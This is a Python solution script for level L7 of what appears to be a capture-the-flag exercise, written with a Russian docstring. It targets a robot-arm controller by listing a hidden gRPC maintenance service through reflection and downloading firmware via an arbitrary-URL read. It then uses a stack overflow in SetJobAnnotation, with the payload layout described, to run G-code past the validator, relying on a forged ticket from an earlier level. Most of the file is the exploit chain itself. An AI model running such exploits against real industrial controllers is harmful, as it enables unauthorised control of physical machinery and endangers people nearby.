#!/usr/bin/env python3
"""L7: скрытая служба, прошивка контроллера и переполнение в SetJobAnnotation.

    python3 l7_overflow.py --controller fd4d:6f76:1:2::20 --sport 40000 [--ticket <билет>]

1. Reflection перечисляет службы контроллера. В выданном proto только Controller,
   а список отдаёт ещё controller.v1.maint.MaintenanceApi.
2. LoadJobCard читает любой URL с файл-сервера контроллера: так забираются части
   прошивки controllerd.fw.gz.part-NN.
3. В прошивке видно, что SetJobAnnotation копирует заметку в буфер note[64] на
   стеке без проверки длины, а следом лежит длина программы задания. Заметка
   «G-code, добитый нулями до 64 байт, и длина программы как little-endian u64»
   заставляет контроллер исполнить этот G-code мимо валидатора.

Скрипт поворачивает основание на +10° и возвращает его на место. Гриппер не
трогается. Без --ticket билет получает решение L5 (l5_forge.py).
"""

from pathlib import Path

import common


def main() -> int:
    parser = common.player_parser(__doc__.splitlines()[0])
    parser.add_argument("--ticket", help="сервисный билет; по умолчанию решение L5")
    parser.add_argument("--l6", type=Path, default=common.L6_CLIENT, help="клиент моста")
    parser.add_argument("--proto", type=Path, default=common.PROTO_DIR, help="каталог proto")
    args = parser.parse_args()
    desk, bridge = common.desk_and_bridge(args.controller, args.sport)
    ticket = args.ticket or common.staff_ticket(desk, args.sport)[0]
    stubs = common.protoc_stubs(args.proto)
    tunnels, channel = common.tunnel(args, bridge, ticket, common.LISTEN_L7)
    try:
        services = common.reflection_services(channel)
        common.out("L7", "services: " + ", ".join(services))
        if common.HIDDEN not in services:
            raise RuntimeError(f"hidden service not listed: {services}")
        parts, sha = common.firmware_sha(stubs, channel)
        common.out("L7", f"firmware: {parts} parts, sha256 {sha[:16]}")
        before = common.read_pose(stubs, channel)
        common.out("L7", f"pose before: {before}")
        common.base_roundtrip(stubs, channel, before)
    finally:
        channel.close()
        tunnels.close_all()
    common.out("L7", "arm restored, gripper untouched")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
